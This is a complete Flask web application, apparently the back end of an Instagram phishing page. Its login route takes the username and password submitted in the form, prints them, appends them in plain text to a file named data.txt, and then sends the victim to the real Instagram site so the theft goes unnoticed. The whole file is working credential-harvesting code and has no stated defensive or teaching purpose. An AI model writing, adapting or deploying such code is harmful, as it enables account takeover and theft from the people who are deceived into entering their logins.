from flask import Flask, render_template, request, redirect

app = Flask(__name__)

@app.route('/')
def home():
    return render_template('index.html')

@app.route('/login', methods=['POST'])
def login():
    print("=== LOGIN HIT ===")

    username = request.form.get('username')
    password = request.form.get('password')

    print("Username:", username)
    print("Password:", password)

    # Store credentials
    with open("data.txt", "a") as f:
        f.write(f"{username},{password}\n")

    # Redirect to official Instagram
    return redirect("https://www.instagram.com/")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=10000)